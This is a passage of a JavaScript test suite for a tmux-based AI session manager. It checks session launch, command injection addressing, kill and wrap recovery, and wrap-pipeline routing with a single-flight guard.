      // session works, and omitting it keeps the pre-existing behaviour exactly.
      for (const name of ['tc-wedge-id-match', 'tc-wedge-id-absent']) {
        const session = startWrapping(name);
        const realCommit = git.commit;
        const realIsRepo = git.isGitRepo;
        git.isGitRepo = () => false;
        git.commit = () => ({ committed: false });
        try {
          const result = name.endsWith('match')
            ? sessions.completeWrap('wedge-wrap', undefined, session.id)
            : sessions.completeWrap('wedge-wrap');
          assert.equal(result.error, null, name);
          assert.equal(store.sessions.get(session.id).status, 'wrapped', name);
        } finally {
          git.commit = realCommit;
          git.isGitRepo = realIsRepo;
          cleanup(session.id);
        }
      }
    });

    it('launchSession clears a session whose pane tmux ANSWERED was dead, and proceeds', () => {
      // The launch-path counterpart, and it exists because a mutation proved it
      // was missing: widening the refusal from `!probe.answered` to
      // `!probe.live` survived the whole suite. That mutation would refuse every
      // launch after a session whose pane is genuinely gone — the project
      // becomes unlaunchable with nothing to un-stick it.
      const session = startWrapping('tc-wedge-wrap-dead-launch');
      const realProbe = tmux.probeSession;
      const realCreate = tmux.createSession;
      const realDetect = engines.detectEngine;
      tmux.probeSession = () => ({ live: false, answered: true, cause: null });
      tmux.createSession = () => true;
      engines.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });
      try {
        const result = sessions.launchSession('wedge-wrap');

        assert.equal(store.sessions.get(session.id).status, 'crashed',
          'tmux answered that the pane is gone, so the row records a death that was observed');
        assert.ok(result.session,
          'and the launch proceeds — refusing here would brick the project');
      } finally {
        tmux.probeSession = realProbe;
        tmux.createSession = realCreate;
        engines.detectEngine = realDetect;
        cleanup(session.id);
        const active = store.sessions.getActive(projectId);
        if (active) store.sessions.kill(active.id, 'test cleanup');
      }
    });
  });

  describe('getSessionStatus (no active session)', () => {
    let sessions;
    const tmux = require('../lib/tmux');

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns null for unknown project', () => {
      const status = sessions.getSessionStatus('nonexistent-project');
      assert.equal(status, null);
    });

    it('returns inactive status with last session', () => {
      const status = sessions.getSessionStatus('prime-test');
      assert.ok(status);
      assert.equal(status.active, false);
      assert.equal(status.project, 'prime-test');
      assert.ok(status.lastSession);
      assert.equal(status.lastSession.status, 'wrapped');
    });

    it('returns active+untracked when tmux session exists but DB has no active record', () => {
      // Stubs `probeSession`, which is the seam this branch reads now — it moved
      // off `hasSession` because that boolean answers false both for a pane that
      // is gone and for a tmux too wedged to reply, and the code below this
      // branch states an absence. Stubbing the old name would leave the REAL
      // probe running: the assertions would then be measuring this machine's
      // tmux rather than the branch, and would pass or fail by accident.
      const originalProbe = tmux.probeSession;
      tmux.probeSession = (name) => ({
        live: name === 'prime-test', answered: true, cause: null
      });
      try {
        // prime-test has a wrapped (not active) DB session, but tmux says it exists
        const status = sessions.getSessionStatus('prime-test');
        assert.ok(status);
        assert.equal(status.active, true);
        assert.equal(status.untracked, true);
        assert.equal(status.tmuxSession, 'prime-test');
        assert.equal(status.engine, null);
      } finally {
        tmux.probeSession = originalProbe;
      }
    });
  });

  describe('injectCommand', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns error for unknown project', () => {
      const result = sessions.injectCommand('nonexistent', 'ls');
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('not found'));
    });

    it('returns error when no active session', () => {
      const result = sessions.injectCommand('prime-test', 'ls');
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('No active session'));
    });

    it('rejects commands exceeding 4096 characters', () => {
      const longCommand = 'x'.repeat(4097);
      const result = sessions.injectCommand('prime-test', longCommand);
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('maximum length'));
    });
  });

  // ── injectCommand explicit session addressing (MED-7Q4C) ──
  //
  // `getActive` is a project-scoped "most recently started active session"
  // lookup, and nothing in the schema forbids a project holding two. A caller
  // that resolves a session itself (medusa-wake judges a pane idle) must be able
  // to address THAT session, or judgment and delivery silently diverge.

  describe('injectCommand with options.sessionId', () => {
    let sessions;
    let tmux;
    let projectId;
    let sent;
    let started = [];
    let originalHasSession;
    let originalSendKeys;

    before(() => {
      sessions = require('../lib/sessions');
      tmux = require('../lib/tmux');

      const projDir = path.join(projectsDir, 'inject-multi');
      fs.mkdirSync(projDir, { recursive: true });
      projectId = store.projects.create({
        name: 'inject-multi',
        path: projDir,
        engine: 'claude'
      }).id;
    });

    beforeEach(() => {
      sent = [];
      originalHasSession = tmux.hasSession;
      originalSendKeys = tmux.sendKeys;
      tmux.hasSession = () => true;
      tmux.sendKeys = (session, command, options) => { sent.push({ session, command, options }); };
    });

    // Kill every session these tests started, pass or fail — an assertion that
    // throws before an inline cleanup would otherwise leak an active session
    // into the suites that follow.
    afterEach(() => {
      tmux.hasSession = originalHasSession;
      tmux.sendKeys = originalSendKeys;
      for (const s of started) {
        if (store.sessions.get(s.id).status === 'active') store.sessions.kill(s.id, 'test cleanup');
      }
      started = [];
    });

    /** Start a session and register it for unconditional afterEach cleanup. */
    function startSession(tmuxSession, owningProjectId = projectId) {
      const s = store.sessions.start({ projectId: owningProjectId, engineId: 'claude', tmuxSession });
      started.push(s);
      return s;
    }

    // #1507 — the clear before the paste locates the composer through the
    // session's engine, so the engine handed to tmux is the one that decides
    // whether a draft is recorded at all.
    it('hands tmux the session\'s own engine, not the project\'s', () => {
      const own = store.sessions.start({ projectId, engineId: 'codex', tmuxSession: 'tc-engine-own' });
      started.push(own);
      assert.notEqual(store.projects.get(projectId).engineId, 'codex', 'fixture precondition: the two differ');
      assert.equal(sessions.injectCommand('inject-multi', 'ls', { sessionId: own.id }).ok, true);
      assert.equal(sent.at(-1).options.engineId, 'codex');
    });

    it('sends to the addressed session, not to getActive\'s pick', () => {
      const a = startSession('tc-multi-a');
      const b = startSession('tc-multi-b');

      // Derive the target from getActive's ACTUAL pick rather than assuming the
      // tie-break, then address the other one — so the assertion proves the
      // sessionId is honored no matter which way the ordering falls.
      const picked = store.sessions.getActive(projectId);
      const other = [a, b].find((s) => s.id !== picked.id);

      const result = sessions.injectCommand('inject-multi', 'wake up', { sessionId: other.id });
      assert.equal(result.ok, true);
      assert.equal(sent.length, 1);
      assert.equal(sent[0].session, other.tmuxSession);
      assert.notEqual(sent[0].session, picked.tmuxSession, 'sessionId must override the getActive lookup');
    });

    it('still resolves getActive when no sessionId is given', () => {
      startSession('tc-multi-solo');
      const result = sessions.injectCommand('inject-multi', 'wake up');
      assert.equal(result.ok, true);
      assert.equal(sent[0].session, 'tc-multi-solo');
    });

    it('refuses a session belonging to another project', () => {
      const foreign = startSession('tc-foreign', store.projects.getByName('prime-test').id);
      startSession('tc-multi-own');
      const result = sessions.injectCommand('inject-multi', 'wake up', { sessionId: foreign.id });
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('not a session of'));
      assert.equal(sent.length, 0, 'a foreign id must not fall back to this project\'s own pane');
    });

    it('refuses a session that is no longer active', () => {
      const dead = startSession('tc-multi-dead');
      store.sessions.kill(dead.id, 'test');
      const result = sessions.injectCommand('inject-multi', 'wake up', { sessionId: dead.id });
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('not active'));
      assert.equal(sent.length, 0, 'a dead session\'s stale tmux name must never be addressed');
    });

    it('refuses an unknown session id', () => {
      const result = sessions.injectCommand('inject-multi', 'wake up', { sessionId: 999999 });
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('not a session of'));
      assert.equal(sent.length, 0);
    });

    // #2854: a single-line serverPrefix stamp joined with '\n' turns a
    // single-line peer `/command` injection into a two-line bracketed
    // paste, which some engine TUIs submit on the first Enter and leave
    // the prefix's own line stranded, unsubmitted. Joined with a single
    // space instead, when `command` is itself single-line.
    it('joins a single-line serverPrefix and a single-line command with a single space, not a newline', () => {
      startSession('tc-prefix-single');
      const result = sessions.injectCommand('inject-multi', '1', { serverPrefix: '[DIRECT INPUT from project "x", verified by TangleClaw]' });
      assert.equal(result.ok, true);
      assert.equal(sent[0].command, '[DIRECT INPUT from project "x", verified by TangleClaw] 1');
      assert.ok(!sent[0].command.includes('\n'));
    });

    it('keeps the newline join when command is itself multi-line -- nothing to strand, already two lines', () => {
      startSession('tc-prefix-multi');
      const result = sessions.injectCommand('inject-multi', 'line one\nline two', { serverPrefix: '[DIRECT INPUT from project "x", verified by TangleClaw]' });
      assert.equal(result.ok, true);
      assert.equal(sent[0].command, '[DIRECT INPUT from project "x", verified by TangleClaw]\nline one\nline two');
    });

    it('sends command unprefixed when no serverPrefix is given, whatever the join rule would otherwise be', () => {
      startSession('tc-prefix-none');
      const result = sessions.injectCommand('inject-multi', 'ls');
      assert.equal(result.ok, true);
      assert.equal(sent[0].command, 'ls');
    });

    it('a serverPrefix stamp ahead of a slash command still reaches the pane unmangled -- the slash refusal is the ROUTE\'s job, not this function\'s', () => {
      startSession('tc-prefix-slash');
      const result = sessions.injectCommand('inject-multi', '/clear', { serverPrefix: '[DIRECT INPUT from the Project Master, verified by TangleClaw]' });
      assert.equal(result.ok, true);
      assert.equal(sent[0].command, '[DIRECT INPUT from the Project Master, verified by TangleClaw] /clear');
    });
  });

  describe('peek', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns error for unknown project', () => {
      const result = sessions.peek('nonexistent');
      assert.equal(result.lines, null);
      assert.ok(result.error.includes('not found'));
    });

    it('returns error when no active session', () => {
      const result = sessions.peek('prime-test');
      assert.equal(result.lines, null);
      assert.ok(result.error.includes('No active session'));
    });

    it('accepts options object with lines param', () => {
      const result = sessions.peek('nonexistent', { lines: 50 });
      assert.equal(result.lines, null);
      assert.ok(result.error.includes('not found'));
    });

    it('accepts options object with full param', () => {
      const result = sessions.peek('nonexistent', { full: true });
      assert.equal(result.lines, null);
      assert.ok(result.error.includes('not found'));
    });
  });

  describe('triggerWrap', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns error for unknown project', async () => {
      const result = await sessions.triggerWrap('nonexistent');
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('not found'));
    });

    it('returns error when no active session', async () => {
      const result = await sessions.triggerWrap('prime-test');
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('No active session'));
    });
  });

  describe('killSession', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns error for unknown project', () => {
      const result = sessions.killSession('nonexistent');
      assert.equal(result.session, null);
      assert.ok(result.error.includes('not found'));
    });

    it('returns error when no active session', () => {
      const result = sessions.killSession('prime-test');
      assert.equal(result.session, null);
      assert.ok(result.error.includes('No active session'));
    });

    it('releases document locks on kill', () => {
      const project = store.projects.getByName('prime-test');

      // Create a group, doc, and lock
      const group = store.projectGroups.create({ name: 'KillLockGroup' });
      store.projectGroups.addMember(group.id, project.id);
      const doc = store.sharedDocs.create({
        groupId: group.id,
        name: 'KillLockDoc',
        filePath: '/tmp/kill-lock.md',
        injectIntoConfig: true
      });

      // Start a session
      const session = store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'kill-lock-test'
      });

      // Acquire lock
      store.documentLocks.acquire(doc.id, session.id, 'prime-test');
      assert.ok(store.documentLocks.check(doc.id), 'Lock should be acquired');

      // Kill the session
      sessions.killSession('prime-test');

      // Lock should be released
      assert.equal(store.documentLocks.check(doc.id), null, 'Lock should be released after kill');

      // Clean up
      store.sharedDocs.delete(doc.id);
      store.projectGroups.delete(group.id);
    });
  });

  describe('killSession recovers a stuck wrap + orphan tmux (#105)', () => {
    let sessions;
    const tmux = require('../lib/tmux');
    let originalHasSession;
    let originalKillSession;
    let killedTmux;

    before(() => {
      sessions = require('../lib/sessions');
    });

    beforeEach(() => {
      originalHasSession = tmux.hasSession;
      originalKillSession = tmux.killSession;
      killedTmux = [];
      tmux.killSession = (name) => { killedTmux.push(name); };
    });

    afterEach(() => {
      tmux.hasSession = originalHasSession;
      tmux.killSession = originalKillSession;
      // Cleanup any leftover live rows so tests are independent
      const project = store.projects.getByName('prime-test');
      if (project) {
        let active = store.sessions.getActive(project.id);
        while (active) {
          store.sessions.kill(active.id, 'test cleanup');
          active = store.sessions.getActive(project.id);
        }
      }
    });

    it('kills a session stuck mid-wrap when tmux is alive', () => {
      // A session holds `active` for the whole of its wrap, so "stuck mid-wrap"
      // and "running" are the same row to this button — which is the point:
      // the kill affordance exists precisely for a wrap that never finished.
      const project = store.projects.getByName('prime-test');
      store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'kill-wrapping-alive'
      });
      tmux.hasSession = (name) => name === 'kill-wrapping-alive';

      const result = sessions.killSession('prime-test', 'user kill while wrapping');

      assert.equal(result.error, null);
      assert.ok(result.session, 'should return killed session');
      assert.equal(result.session.status, 'killed');
      assert.deepEqual(killedTmux, ['kill-wrapping-alive'], 'tmux session should be killed');
    });

    it('kills a session stuck mid-wrap when tmux is already dead — reconciles DB only', () => {
      const project = store.projects.getByName('prime-test');
      store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'kill-wrapping-dead'
      });
      tmux.hasSession = () => false;

      const result = sessions.killSession('prime-test');

      assert.equal(result.error, null);
      assert.ok(result.session);
      assert.equal(result.session.status, 'killed');
      assert.deepEqual(killedTmux, [], 'should not call tmux.killSession when session is dead');
    });

    it('reports the true status when the session ended before the kill landed', () => {
      // A wrap finishing between the lookup and the write. The operator's ask is
      // met — the pane is gone — but the row says `wrapped`, and that is what
      // the caller must get back. `reconciled` is NOT set: that flag means there
      // was no row at all, and its route branch answers without a sessionId.
      const project = store.projects.getByName('prime-test');
      const session = store.sessions.start({
        projectId: project.id, engineId: 'claude', tmuxSession: 'kill-lost-the-race'
      });
      const realKill = store.sessions.kill;
      store.sessions.kill = (id, reason) => {
        store.sessions.wrap(id, 'wrapped first');
        return realKill.call(store.sessions, id, reason);
      };
      tmux.hasSession = () => true;
      try {
        const result = sessions.killSession('prime-test', 'operator pressed Kill');
        assert.equal(result.error, null);
        assert.equal(result.session.id, session.id);
        assert.equal(result.session.status, 'wrapped',
          'the row says how it actually ended, not how this call meant to end it');
        assert.notEqual(result.reconciled, true, 'a row existed — this is not orphan reconciliation');
        assert.deepEqual(killedTmux, ['kill-lost-the-race'], 'the pane still goes');
      } finally {
        store.sessions.kill = realKill;
      }
    });

    it('reconciles orphan tmux when no DB row exists', () => {
      // No live row — but tmux still has a session.
      tmux.hasSession = (name) => name === 'prime-test';

      const result = sessions.killSession('prime-test', 'cleanup orphan');

      assert.equal(result.error, null);
      assert.equal(result.session, null);
      assert.equal(result.reconciled, true);
      assert.deepEqual(killedTmux, ['prime-test'], 'orphan tmux should be killed under the project name');
    });

    it('returns NOT_FOUND-style error when no DB row and no orphan tmux', () => {
      tmux.hasSession = () => false;

      const result = sessions.killSession('prime-test');

      assert.equal(result.session, null);
      assert.ok(result.error.includes('No active session'));
      assert.ok(!result.reconciled);
      assert.deepEqual(killedTmux, []);
    });

    it('targets the most recently started row when a project somehow has two', () => {
      // Defensive: there should not normally be two live rows for one project,
      // but if a bug allows it the kill button must resolve to the one the
      // operator is looking at — the newest — rather than an older orphan.
      const project = store.projects.getByName('prime-test');
      const older = store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'kill-priority-older'
      });
      const newer = store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'kill-priority-newer'
      });
      tmux.hasSession = () => true;

      const result = sessions.killSession('prime-test');

      assert.equal(result.session.id, newer.id, 'should target the newest live row');
      assert.deepEqual(killedTmux, ['kill-priority-newer']);

      store.sessions.kill(older.id, 'test cleanup');
    });
  });

  describe('completeWrap', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns error for unknown project', () => {
      const result = sessions.completeWrap('nonexistent', 'summary');
      assert.equal(result.session, null);
      assert.ok(result.error.includes('not found'));
    });

    it('releases document locks on wrap', () => {
      const project = store.projects.getByName('prime-test');

      // Create a group, doc, and lock
      const group = store.projectGroups.create({ name: 'WrapLockGroup' });
      store.projectGroups.addMember(group.id, project.id);
      const doc = store.sharedDocs.create({
        groupId: group.id,
        name: 'WrapLockDoc',
        filePath: '/tmp/wrap-lock.md',
        injectIntoConfig: true
      });

      // Start a session
      const session = store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'wrap-lock-test'
      });

      // Acquire lock
      store.documentLocks.acquire(doc.id, session.id, 'prime-test');
      assert.ok(store.documentLocks.check(doc.id), 'Lock should be acquired');

      sessions.completeWrap('prime-test', 'test wrap');

      // Lock should be released
      assert.equal(store.documentLocks.check(doc.id), null, 'Lock should be released after wrap');

      // Clean up
      store.sharedDocs.delete(doc.id);
      store.projectGroups.delete(group.id);
    });
  });

  describe('triggerWrap (methodology-driven)', () => {
    let sessions;
    const tmux = require('../lib/tmux');
    let originalSendKeys;
    let originalHasSession;
    let sentCommand;

    // Shared empty-pipeline-result stub used by wrap-routing tests that
    // don't care about the pipeline body (only the routing contract).
    // Frozen so a test can't accidentally mutate the shared instance.
    const EMPTY_PIPELINE_RESULT = Object.freeze({
      ok: true, blockedAt: null, results: [], commitSha: null, summary: null, error: null
    });

    before(() => {
      sessions = require('../lib/sessions');
    });

    beforeEach(() => {
      originalSendKeys = tmux.sendKeys;
      originalHasSession = tmux.hasSession;
      sentCommand = null;
      tmux.sendKeys = (name, cmd, opts) => { sentCommand = cmd; };
      tmux.hasSession = () => true;
    });

    afterEach(() => {
      tmux.sendKeys = originalSendKeys;
      tmux.hasSession = originalHasSession;
      // Cleanup live sessions
      const project = store.projects.getByName('prime-test');
      if (project) {
        const active = store.sessions.getActive(project.id);
        if (active) store.sessions.kill(active.id, 'test cleanup');
      }
    });

    // Retirement pins — the legacy V1 NL-prompt-via-tmux wrap and its
    // `projConfig.wrapV2` opt-out gate are deleted (backlog WRP-2Q6H).
    // The consolidated legacy-behavior tests (byte-equal NL prompt pin,
    // wrapping-status transition, #101 no-version-protocol-in-prompt
    // pins) asserted a code path that no longer exists; these pins
    // replace them with the retired contract: every trigger routes to
    // the pipeline runner, whatever the on-disk flag says.
    it('explicit wrapV2:false on disk still routes to the pipeline runner (legacy opt-out retired)', async () => {
      const project = store.projects.getByName('prime-test');
      const session = store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'trigger-wrap-optout-retired-test'
      });
      store.projectConfig.save(project.path, {
        ...store.projectConfig.load(project.path),
        wrapV2: false
      });

      const wrapPipelineMod = require('../lib/wrap-pipeline');
      const realRun = wrapPipelineMod.runWrapPipeline;
      let pipelineCalls = 0;
      wrapPipelineMod.runWrapPipeline = async () => { pipelineCalls += 1; return EMPTY_PIPELINE_RESULT; };

      try {
        const result = await sessions.triggerWrap('prime-test');
        assert.equal(pipelineCalls, 1, 'stale wrapV2:false must not divert the wrap — the pipeline is the only path');
        assert.equal(result.ok, true);
        assert.equal(result.sessionId, session.id);
        assert.equal(sentCommand, null, 'no NL prompt may be sent to tmux — the legacy sender is gone');
        assert.ok(result.pipelineResult, 'result carries the structured pipeline output');
        assert.ok(Array.isArray(result.wrapSteps), 'legacy response fields survive for the frontend poller');
        assert.ok(Array.isArray(result.captureFields));
        assert.equal(result.wrapCommand, null, 'no legacy wrapCommand exists');
      } finally {
        wrapPipelineMod.runWrapPipeline = realRun;
        const cfg = store.projectConfig.load(project.path);
        delete cfg.wrapV2;
        store.projectConfig.save(project.path, cfg);
      }
    });

    // #101 — TC owns the project-version writer. The pipeline path
    // records the pre-wrap version directly (never by instructing the
    // AI), same contract the legacy path carried.
    it('writes project-version.txt directly during a pipeline wrap (#101)', async () => {
      const project = store.projects.getByName('prime-test');
      store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'trigger-wrap-tc-writer-test'
      });

      const cachePath = path.join(project.path, '.tangleclaw', 'project-version.txt');
      // Remove any prior recording so we can detect this wrap's write.
      try { fs.rmSync(cachePath, { force: true }); } catch {}

      const wrapPipelineMod = require('../lib/wrap-pipeline');
      const realRun = wrapPipelineMod.runWrapPipeline;
      wrapPipelineMod.runWrapPipeline = async () => EMPTY_PIPELINE_RESULT;

      try {
        await sessions.triggerWrap('prime-test');
        assert.ok(fs.existsSync(cachePath), 'wrap should produce the version cache file');
        const body = fs.readFileSync(cachePath, 'utf8');
        assert.match(body, /^version:\s*\S+/m, 'cache file should contain a version: line');
        assert.match(body, /^source:\s*\S+/m, 'cache file should contain a source: line');
        assert.match(body, /^recorded_at:\s*\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$/m, 'recorded_at should be ISO-8601 UTC');
      } finally {
        wrapPipelineMod.runWrapPipeline = realRun;
      }
    });

    it('routes through the wrap pipeline runner and does NOT send tmux command (#139 Chunk 3)', async () => {
      const project = store.projects.getByName('prime-test');
      store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'trigger-wrap-pipeline-test'
      });

      // Chunk 9 made the `commit` step a real handler — it would
      // shell out to `git status` on the test project's path, which
      // isn't a git repo. Stub it back to a no-op for this routing-
      // contract test; real commit-step behavior is covered in
      // `test/wrap-pipeline.test.js`. Also stub the other real Chunk
      // 4–8 handlers that hit live OS state (lint/test/ai-content/
      // priming-roll/pr-check) so the routing assertion
      // doesn't accidentally trip on a missing tmux session.
      const wrapPipelineMod = require('../lib/wrap-pipeline');
      const realKinds = ['lint', 'test', 'ai-content', 'learnings-db-write', 'rule-proposal', 'priming-roll', 'pr-check', 'pr-merge', 'commit', 'features-toc', 'project-map', 'index-describe'];
      const dispatchOrig = {};
      const noopRun = async () => ({ ok: true, status: 'done', output: null, blockers: [] });
      for (const kind of realKinds) {
        dispatchOrig[kind] = wrapPipelineMod.STEP_DISPATCH[kind];
        wrapPipelineMod.STEP_DISPATCH[kind] = { run: noopRun };
      }

      try {
        const result = await sessions.triggerWrap('prime-test');
        assert.equal(result.ok, true, 'a pipeline of no-op stubs returns ok:true');
        assert.equal(sentCommand, null, 'the wrap path must not send any tmux command');
        assert.ok(result.pipelineResult, 'the result carries the structured pipeline output');
        // The count is read off the shared pipeline, never written here. The
        // step list has grown six times, and every literal that recorded how
        // many there were went stale before the code did — the last one was
        // wrong by two, sitting directly above this assertion.
        assert.equal(result.pipelineResult.results.length,
          require('../lib/wrap-default-pipeline').steps().length,
          'every step of the code-owned pipeline reports a result');
        assert.equal(result.wrapCommand, null, 'the pipeline reports no legacy wrapCommand');
      } finally {
        for (const kind of realKinds) {
          wrapPipelineMod.STEP_DISPATCH[kind] = dispatchOrig[kind];
        }
      }
    });

    it('#334 — webui session (null tmux) routes to the wrap pipeline; ai-content steps SKIP (not halt)', async () => {
      const project = store.projects.getByName('prime-test');
      const origCfg = store.projectConfig.load(project.path);
      // WebUI/OpenClaw session: no tmux pane by design (sessions.js records
      // tmuxSession:null, sessionMode:'webui').
      store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: null,
        sessionMode: 'webui'
      });

      // Stub the OS-hitting handlers, but leave `ai-content` REAL so the
      // webui-skip path is exercised end-to-end. The content ai-content steps
      // are blocker:true — if the webui skip regresses, they return `blocked`
      // (no tmux) and HALT the pipeline, failing this test.
      const wrapPipelineMod = require('../lib/wrap-pipeline');
      const stubbedKinds = ['lint', 'test', 'priming-roll', 'pr-check', 'pr-merge', 'commit', 'features-toc', 'project-map', 'index-describe', 'continuity-write'];
      const dispatchOrig = {};
      const noopRun = async () => ({ ok: true, status: 'done', output: null, blockers: [] });
      for (const kind of stubbedKinds) {
        dispatchOrig[kind] = wrapPipelineMod.STEP_DISPATCH[kind];
        wrapPipelineMod.STEP_DISPATCH[kind] = { run: noopRun };
      }

      try {
        const result = await sessions.triggerWrap('prime-test');
        assert.equal(result.ok, true, 'a webui wrap completes (ai-content skipped, not halted)');
        assert.notEqual(result.error && result.error.includes('No active session'), true,
          'webui session must NOT be rejected as "no active session"');
        assert.equal(sentCommand, null, 'the wrap path must not send any tmux command');
        assert.equal(result.pipelineResult.blockedAt, null, 'webui wrap did not halt at any blocker step');
        const aiSteps = result.pipelineResult.results.filter((r) => r.kind === 'ai-content');
        assert.ok(aiSteps.length >= 1, 'pipeline has ai-content steps');
        for (const s of aiSteps) {
          assert.equal(s.status, 'skipped', `ai-content step ${s.stepId} must skip on webui, not block`);
        }
      } finally {
        store.projectConfig.save(project.path, origCfg);
        for (const kind of stubbedKinds) {
          wrapPipelineMod.STEP_DISPATCH[kind] = dispatchOrig[kind];
        }
        const active = store.sessions.getActive(project.id);
        if (active) store.sessions.wrap(active.id, 'test cleanup');
      }
    });

    it('webui session with a stale wrapV2:false runs the pipeline (retired opt-out cannot strand it)', async () => {
      // Before the legacy strip, wrapV2:false + null tmux was a dead end
      // (the legacy wrap needed a pane). Now the stale key is ignored and
      // the tmux-free pipeline serves the session.
      const project = store.projects.getByName('prime-test');
      const origCfg = store.projectConfig.load(project.path);
      store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: null,
        sessionMode: 'webui'
      });
      store.projectConfig.save(project.path, { ...origCfg, wrapV2: false });

      const wrapPipelineMod = require('../lib/wrap-pipeline');
      const realRun = wrapPipelineMod.runWrapPipeline;
      wrapPipelineMod.runWrapPipeline = async () => EMPTY_PIPELINE_RESULT;

      try {
        const result = await sessions.triggerWrap('prime-test');
        assert.equal(result.ok, true, 'stale opt-out must not produce an error for a webui session');
        assert.ok(result.pipelineResult, 'pipeline served the wrap');
        assert.equal(sentCommand, null, 'must not send keys to a null tmux pane');
      } finally {
        wrapPipelineMod.runWrapPipeline = realRun;
        store.projectConfig.save(project.path, origCfg);
        const active = store.sessions.getActive(project.id);
        if (active) store.sessions.wrap(active.id, 'test cleanup');
      }
    });

    // #583 — THE incident regression pin. 2026-07-16: a wrap POST died with
    // a mid-flight server restart, the operator re-POSTed, and a second full
    // pipeline re-fired every AI content step from step 0. Client-side
    // single-flight (#519) can't span tabs/devices/reloads — the guard must
    // live server-side: one running pipeline per project, a concurrent
    // trigger rejected WITHOUT starting a second pipeline, and the finished
    // run's result retrievable after the triggering connection is gone.
    it('#583 — second triggerWrap while a wrap pipeline is in flight is rejected and starts NO second pipeline', async () => {
      const project = store.projects.getByName('prime-test');
      store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'trigger-wrap-single-flight-test'
      });
      const wrapPipelineMod = require('../lib/wrap-pipeline');
      const wrapRunRegistry = require('../lib/wrap-run-registry');
      wrapRunRegistry._resetForTests();
      const realRun = wrapPipelineMod.runWrapPipeline;
      let pipelineCalls = 0;
      let releaseGate;
      const gate = new Promise((resolve) => { releaseGate = resolve; });
      wrapPipelineMod.runWrapPipeline = async (projectName, options) => {
        pipelineCalls += 1;
        // Report progress like the real runner would, then hold the
        // pipeline open so the second trigger races a genuinely-running run.
        if (options && typeof options.onStepEvent === 'function') {
          options.onStepEvent({ type: 'step-start', stepId: 'changelog-update', kind: 'ai-content' });
        }
        await gate;
        return { ok: true, blockedAt: null, results: [], commitSha: null, summary: null, error: null };
      };

      try {
        // Kept running (#1558), so the same session can wrap again below.
        const first = sessions.triggerWrap('prime-test', { keepSessionRunning: true });
        // Let the first trigger claim the registry slot before racing it.
        await new Promise((resolve) => setImmediate(resolve));

        const status = sessions.getWrapRunStatus('prime-test');
        assert.equal(status.running, true, 'registry reports the run while in flight');
        assert.equal(status.currentStepId, 'changelog-update', 'progress hook feeds the registry');

        const second = await sessions.triggerWrap('prime-test');
        assert.equal(second.ok, false, 'concurrent wrap is rejected');
        assert.equal(second.code, 'WRAP_IN_PROGRESS', 'rejection carries the machine-readable code');
        assert.ok(second.wrapRun && typeof second.wrapRun.startedAt === 'number',
          'rejection carries the running run info (since when)');
        assert.equal(pipelineCalls, 1, 'THE PIN: the second trigger must not start a second pipeline');

        releaseGate();
        const firstResult = await first;
        assert.equal(firstResult.ok, true, 'the original wrap completes normally');

        const after = sessions.getWrapRunStatus('prime-test');
        assert.equal(after.running, false, 'registry frees the slot on completion');
        assert.ok(after.result && after.result.pipelineResult,
          'the finished result stays retrievable for a client whose POST connection died');
        assert.equal(typeof after.finishedAt, 'number', 'finishedAt recorded for freshness checks');

        // With the run finished, a NEW wrap may start (explicit human retry).
        const third = await sessions.triggerWrap('prime-test');
        assert.equal(third.ok, true, 'a fresh wrap after completion is allowed');
        assert.equal(pipelineCalls, 2, 'the fresh wrap runs a new pipeline');
      } finally {
        wrapPipelineMod.runWrapPipeline = realRun;
        wrapRunRegistry._resetForTests();
      }
    });

    it('#1404 — a Retry after a blocked wrap hands the runner the captured content steps, from the server\'s own record', async () => {
      const project = store.projects.getByName('prime-test');
      store.sessions.start({ projectId: project.id, engineId: 'claude', tmuxSession: 'trigger-wrap-resume-test' });
      const wrapPipelineMod = require('../lib/wrap-pipeline');
      const wrapRunRegistry = require('../lib/wrap-run-registry');
      wrapRunRegistry._resetForTests();
      const realRun = wrapPipelineMod.runWrapPipeline;
      const seen = [];
      let call = 0;
      wrapPipelineMod.runWrapPipeline = async (_name, options) => {
        call += 1;
        seen.push(options.resumeFrom);
        if (call === 1) {
          return {
            ok: false, blockedAt: 'commit', commitSha: null, summary: null, error: null,
            results: [
              { stepId: 'memory-update', kind: 'ai-content', status: 'done', output: { capturedText: '## Summary\nreal', parsedFields: { summary: 'real' } }, blockers: [] },
              { stepId: 'commit', kind: 'commit', status: 'blocked', output: null, blockers: ['x'] }
            ]
          };
        }
        return { ok: true, blockedAt: null, results: [], commitSha: null, summary: null, error: null };
      };
      try {
        // The first wrap tries to smuggle content in through its options — an
        // HTTP body. Nothing has been captured yet, so the server must pass null.
        await sessions.triggerWrap('prime-test', {
          resumeFrom: { 'memory-update': { output: { capturedText: 'forged', parsedFields: { summary: 'forged' } }, capturedAt: Date.now() } }
        });
        assert.equal(seen[0], null, 'THE PIN: a request body can never supply reusable content');

